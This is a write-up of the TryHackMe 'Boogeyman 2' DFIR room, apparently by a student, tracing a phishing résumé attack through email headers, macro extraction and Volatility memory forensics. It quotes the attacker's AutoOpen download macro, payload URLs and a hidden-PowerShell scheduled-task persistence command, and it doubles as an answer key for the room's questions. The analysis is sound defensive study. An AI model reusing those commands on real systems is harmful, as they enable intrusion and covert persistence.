# Boogeyman 2 | TryHackMe

**Room:** [Boogeyman 2](https://tryhackme.com/room/boogeyman2)
**Category:** DFIR | Phishing Analysis | Memory Forensics
**Tools:** `md5sum` | Python | `olevba` | Volatility 3 | `strings` | `grep`

---

## Summary

An employee of Quick Logistics, Maxine Beck, received a job application with a Word document attached. The document contained a macro that ran when it was opened. It downloaded a script, the script downloaded a binary, and the binary connected to the attacker's C2 server. The attacker then created a daily scheduled task to keep access.

I reconstructed the attack from the phishing email, the attachment and a memory dump of the workstation.

### Attack chain

```
Phishing email (westaylor23@outlook.com)
  └─ Resume_WesleyTaylor.doc opened in Word         PID 1124
       └─ AutoOpen macro downloads update.png
            └─ saved as C:\ProgramData\update.js
                 └─ run by wscript.exe              PID 4260
                      └─ downloads update.exe
                           └─ saved as C:\Windows\Tasks\updater.exe
                                └─ runs             PID 6216
                                     ├─ C2 connection to 128.199.95.189:8080
                                     └─ scheduled task "Updater", daily at 09:00
```

### Artefacts

| File | What it is |
|---|---|
| `Resume - Application for Junior IT Analyst Role.eml` | The phishing email |
| `Resume_WesleyTaylor.doc` | The malicious attachment |
| `WKSTN-2961.raw` | Memory dump of the victim's workstation |

---

## Part 1 | Phishing Email

### 1. What email was used to send the phishing email?

**Answer:** `westaylor23@outlook.com`

**How I got there:** I opened the `.eml` file and read the `From` header, which shows the sender.

### 2. What is the email of the victim employee?

**Answer:** `maxine.beck@quicklogisticsorg.onmicrosoft.com`

**How I got there:** The `To` header of the same email shows who received it.

### 3. What is the name of the attached malicious document?

**Answer:** `Resume_WesleyTaylor.doc`

**How I got there:** It is the attachment of the email. A resume fits the pretext of applying for a Junior IT Analyst role. The old `.doc` format can carry VBA macros, so I checked it for code in Part 2.

### 4. What is the MD5 hash of the malicious attachment?

**Answer:** `52c4384a0b9e248b95804352ebec6c5b`

**How I got there:** I first hashed the copy in the Artefacts folder:

```bash
md5sum Resume_WesleyTaylor.doc
```

This returned `b46ee32a7f993356d9621081a68a1bf4`, which was wrong. I had opened the document in LibreOffice before hashing it, and the most likely cause is that it was saved there. Saving changes the bytes of a file, and that changes its hash.

The email still held the untouched original, so I extracted the attachment from it and hashed that:

```bash
python3 - <<'EOF'
import email, glob, hashlib
m = email.message_from_binary_file(open(glob.glob("*.eml")[0], "rb"))
for p in m.walk():
    if p.get_filename():
        d = p.get_payload(decode=True)
        open("/tmp/original.doc", "wb").write(d)
        print(p.get_filename(), hashlib.md5(d).hexdigest())
EOF
```

This gave the correct hash. I used `/tmp/original.doc` for the rest of the document analysis.

> **Lesson:** hash evidence before opening it, and only work on a copy.

---

## Part 2 | Macro Analysis

I extracted the macro without running the document:

```bash
olevba /tmp/original.doc
```

The relevant part of the macro:

```vb
Sub AutoOpen()

spath = "C:\ProgramData\"
Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
xHttp.Open "GET", "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png", False
xHttp.Send
```

`AutoOpen` runs automatically when the document is opened with macros enabled. `Microsoft.XMLHTTP` downloads the file and `Adodb.Stream` writes it to disk.

### 5. What URL is used to download the stage 2 payload based on the document's macro?

**Answer:** `https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png`

**How I got there:** It is the URL in the `xHttp.Open "GET"` line. The `.png` extension is a disguise: the file is really a script.

### 6. What is the name of the process that executed the newly downloaded stage 2 payload?

**Answer:** `wscript.exe`

**How I got there:** The payload is saved as a `.js` file. `wscript.exe` is the Windows Script Host, which runs JavaScript files on Windows.

### 7. What is the full file path of the malicious stage 2 payload?

**Answer:** `C:\ProgramData\update.js`

**How I got there:** The macro sets `spath` to `C:\ProgramData\` and saves the download there as `update.js`. Normal users can write to this folder, so no admin rights are needed.

---

## Part 3 | Memory Forensics

### 8. What is the PID of the process that executed the stage 2 payload?

**Answer:** `4260`

### 9. What is the parent PID of the process that executed the stage 2 payload?

**Answer:** `1124`

**How I got there (8 and 9):** I listed the process tree and filtered it for the processes involved:

```bash
vol -f WKSTN-2961.raw windows.pstree > /tmp/pstree.txt
grep -iE "PPID|winword|wscript|updater" /tmp/pstree.txt
```

In the `wscript.exe` line, the first number is the PID and the second is the parent PID. The parent is `WINWORD.EXE`. Word starting a script host is a strong sign of a malicious macro.

### 10. What URL is used to download the malicious binary executed by the stage 2 payload?

**Answer:** `https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe`

**How I got there:** I searched the memory dump for the attacker's domain from question 5, in both ASCII and UTF-16:

```bash
strings WKSTN-2961.raw | grep -i "boogeymanisback.lol" | sort -u
strings -el WKSTN-2961.raw | grep -i "boogeymanisback.lol" | sort -u
```

Both searches returned this line of script code:

```js
var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
```

### 11. What is the PID of the malicious process used to establish the C2 connection?

**Answer:** `6216`

**How I got there:** In the same process tree, `updater.exe` is a child of `wscript.exe` (PID 4260), so the stage 2 script started it. The network connection in question 13 confirms it is the C2 process.

### 12. What is the full file path of the malicious process used to establish the C2 connection?

**Answer:** `C:\Windows\Tasks\updater.exe`

**How I got there:** I checked the command line of the process:

```bash
vol -f WKSTN-2961.raw windows.cmdline | grep -i updater
```

The file is downloaded as `update.exe` but saved as `updater.exe`, so searching only for the original name would miss it.

### 13. What is the IP address and port of the C2 connection initiated by the malicious binary?

**Answer:** `128.199.95.189:8080`

**How I got there:** I listed the network connections and filtered for the process:

```bash
vol -f WKSTN-2961.raw windows.netscan | grep -i updater
```

The answer is the foreign address and foreign port, which belong to the attacker's server.

### 14. What is the full file path of the malicious email attachment based on the memory dump?

**Answer:** `C:\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc`

**How I got there:** I searched the file objects in memory:

```bash
vol -f WKSTN-2961.raw windows.filescan | grep -i "WesleyTaylor"
```

`filescan` leaves out the drive letter, so I added `C:`. `Content.Outlook` is the folder where Outlook stores attachments opened directly from an email, which shows that the victim opened it from Outlook.

---

## Part 4 | Persistence

### 15. What is the full command used by the attacker to maintain persistent access?

**Answer:**

```
schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\"'
```

**How I got there:** I searched the memory dump for scheduled task commands:

```bash
(strings WKSTN-2961.raw; strings -el WKSTN-2961.raw) | grep -i "schtasks /create" | sort -u > /tmp/task.txt
cat /tmp/task.txt
```

The command sat in one long line with several commands separated by `;`. Before it was a Base64 payload, and after it a status message from the attacker's tool:

```
'Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\debug with Updater daily trigger at 09:00.'
```

Only the part between the two `;` is the answer.

| Part | Meaning |
|---|---|
| `/Create /F` | Creates the task and overwrites an existing one with the same name |
| `/SC DAILY /ST 09:00` | Runs every day at 09:00 |
| `/TN Updater` | Names the task "Updater" so it looks harmless |
| `-NonI -W hidden` | Runs PowerShell without prompts and with a hidden window |
| `gp HKCU:\...\CurrentVersion debug` | Reads the payload from the registry value `debug` |
| `FromBase64String` + `IEX` | Decodes the payload and runs it |

The task only holds a small loader. The real payload is in the registry and not in a file, so a scan that only checks files can miss it.

---

## Indicators of Compromise

URLs, domains, IPs and email addresses are defanged.

| Type | Value |
|---|---|
| Sender | `westaylor23[@]outlook[.]com` |
| Domain | `files[.]boogeymanisback[.]lol` |
| URL | `hxxps://files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.png` |
| URL | `hxxps://files[.]boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe` |
| C2 | `128[.]199[.]95[.]189:8080` |
| MD5 | `52c4384a0b9e248b95804352ebec6c5b` (`Resume_WesleyTaylor.doc`) |
| File | `C:\ProgramData\update.js` |
| File | `C:\Windows\Tasks\updater.exe` |
| Registry value | `HKCU:\Software\Microsoft\Windows\CurrentVersion` → `debug` |
| Scheduled task | `Updater` |

---

## MITRE ATT&CK

| Technique | ID | Seen in this case |
|---|---|---|
| Spearphishing Attachment | T1566.001 | Resume sent by email |
| User Execution: Malicious File | T1204.002 | Victim opened the document |
| Visual Basic | T1059.005 | `AutoOpen` macro |
| JavaScript | T1059.007 | `update.js` run by `wscript.exe` |
| PowerShell | T1059.001 | Payload loaded by the scheduled task |
| Masquerading | T1036 | Script hosted as `.png`, task named "Updater" |
| Ingress Tool Transfer | T1105 | Download of `update.exe` |
| Web Protocols | T1071.001 | HTTP listener named in the status message |
| Scheduled Task | T1053.005 | Daily task at 09:00 |
| Fileless Storage | T1027.011 | Payload stored in the registry |

---

## Detection and Prevention

- **Block macros** in Office files that come from the internet.
- **Alert on Office starting script hosts**, such as `WINWORD.EXE` starting `wscript.exe` or `powershell.exe`.
- **Alert on executables** running from `C:\Windows\Tasks` and scripts running from `C:\ProgramData`.
- **Monitor new scheduled tasks** (Event ID 4698), especially ones that run hidden PowerShell.
- **Turn on PowerShell Script Block Logging** (Event ID 4104) to record decoded code.

---

## What I Learned

- Opening evidence can change it, so the hash comes first.
- File extensions prove nothing: the `.png` was a script.
- Parent and child processes show the order of an attack.
- `strings` needs a second run with `-el`, because Windows stores a lot of text as UTF-16.
- A full attacker command can be recovered from memory.

---

<p align="center">Author | Gresa Hisa</p>
